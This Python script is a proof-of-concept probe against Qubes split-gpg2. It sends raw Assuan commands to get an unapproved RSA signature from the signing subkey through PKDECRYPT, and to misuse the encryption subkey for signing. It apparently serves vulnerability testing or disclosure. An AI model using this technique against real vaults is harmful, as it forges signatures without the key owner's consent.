#!/usr/bin/python3
"""Raw Assuan probe against qubes.Gpg2 in a split-gpg2 vault qube.

usage: sg2_probe.py <vault-qube> <colons-file> <ssh-pubkey-of-[S]-subkey> <A|B|C>...
Runs in the client qube through the real qrexec path (qrexec-client-vm).
A: SETKEY <[S]> then PKDECRYPT; B: SETKEY <[E]>, SIGKEY <[S]>, PKDECRYPT;
C: SIGKEY <[E]>, SETHASH, PKSIGN.
"""
import base64
import hashlib
import re
import subprocess
import sys

server, colons, sshpub = sys.argv[1:4]
sections = sys.argv[4:]

grips = {}
cap = None
for line in open(colons):
    f = line.rstrip("\n").split(":")
    if f[0] in ("sec", "ssb"):
        cap = f[11]
    elif f[0] == "grp" and cap is not None:
        grips[{"cESC": "C", "c": "C"}.get(cap, cap.upper())] = f[9]
        cap = None
print("keygrips:", grips)

blob = base64.b64decode(open(sshpub).read().split()[1])
parts, i = [], 0
while i < len(blob):
    n = int.from_bytes(blob[i:i + 4], "big"); parts.append(blob[i + 4:i + 4 + n]); i += 4 + n
e = int.from_bytes(parts[1], "big"); n = int.from_bytes(parts[2], "big")
k = (n.bit_length() + 7) // 8

msg = b"probe: this message was never approved for signing"
digest = hashlib.sha256(msg).digest()
der = bytes.fromhex("3031300d060960864801650304020105000420") + digest
em = b"\x00\x01" + b"\xff" * (k - 3 - len(der)) + b"\x00" + der
m = int.from_bytes(em, "big")


class Session:
    def __init__(self):
        self.p = subprocess.Popen(["qrexec-client-vm", server, "qubes.Gpg2"],
                                  stdin=subprocess.PIPE, stdout=subprocess.PIPE)
        self.read()

    def read(self):
        lines = []
        while True:
            line = self.p.stdout.readline()
            if not line:
                lines.append(b"<EOF: connection closed by server>")
                return lines
            line = line.rstrip(b"\n")
            lines.append(line)
            if line.startswith((b"OK", b"ERR", b"INQUIRE")):
                return lines

    def cmd(self, c):
        self.p.stdin.write(c + b"\n"); self.p.stdin.flush()
        r = self.read()
        print("  >", c.decode()[:80], "\n  <", " | ".join(x[:70].decode(errors="replace") for x in r))
        return r

    def send_data(self, data):
        esc = data.replace(b"%", b"%25").replace(b"\r", b"%0D").replace(b"\n", b"%0A")
        self.p.stdin.write(b"D " + esc + b"\nEND\n"); self.p.stdin.flush()
        r = self.read()
        print("  > D <ciphertext> END\n  <", " | ".join(x[:70].decode(errors="replace") for x in r))
        return r

    def close(self):
        try:
            self.p.stdin.close()
        except OSError:
            pass
        self.p.wait(timeout=30)


def unesc(b):
    return re.sub(rb"%([0-9A-Fa-f]{2})", lambda mm: bytes([int(mm.group(1), 16)]), b)


def pkdecrypt_with(s, label):
    ct = b"(7:enc-val(3:rsa(1:a%d:" % k + em + b")))"
    r = s.cmd(b"PKDECRYPT")
    if not r[-1].startswith(b"INQUIRE"):
        print(f"RESULT {label}: PKDECRYPT refused: {r[-1].decode(errors='replace')}")
        return
    r = s.send_data(ct)
    data = b"".join(unesc(x[2:]) for x in r if x.startswith(b"D "))
    mm = re.search(rb"5:value(\d+):", data)
    if not r[-1].startswith(b"OK") or not mm:
        print(f"RESULT {label}: no decryption result ({r[-1][:60]!r})")
        return
    ln = int(mm.group(1)); val = data[mm.end():mm.end() + ln]
    sig = int.from_bytes(val, "big")
    ok = pow(sig, e, n) == m
    print(f"RESULT {label}: PKDECRYPT returned {ln} bytes; pow(result, e, n) == PKCS#1 v1.5 SHA-256 encoding "
          f"of an unapproved message: {ok} -> {'valid RSA signature by the [S] subkey without a PKSIGN prompt' if ok else 'not a signature'}")


if "A" in sections:
    print("\n== A: SETKEY <[S] signing subkey> then PKDECRYPT (signing via the decrypt path)")
    s = Session()
    r = s.cmd(b"SETKEY " + grips["S"].encode())
    if r[-1].startswith(b"OK"):
        pkdecrypt_with(s, "A")
    else:
        print("RESULT A: SETKEY on the [S] subkey refused:", r[-1].decode())
    s.close()

if "B" in sections:
    print("\n== B: SETKEY <[E]> then SIGKEY <[S]> then PKDECRYPT (shared key slot)")
    s = Session()
    s.cmd(b"SETKEY " + grips["E"].encode())
    s.cmd(b"SIGKEY " + grips["S"].encode())
    pkdecrypt_with(s, "B")
    s.close()

if "C" in sections:
    print("\n== C: SIGKEY <[E] encryption subkey> then PKSIGN (user approves the prompt)")
    s = Session()
    r = s.cmd(b"SIGKEY " + grips["E"].encode())
    if r[-1].startswith(b"OK"):
        s.cmd(b"SETHASH 8 " + digest.hex().upper().encode())
        r = s.cmd(b"PKSIGN")
        print("RESULT C:", "signed with the [E] subkey" if r[-1].startswith(b"OK") and any(x.startswith(b"D ") for x in r)
              else "PKSIGN refused: " + r[-1][:60].decode(errors="replace"))
    else:
        print("RESULT C: SIGKEY on the [E] subkey refused:", r[-1].decode())
    s.close()
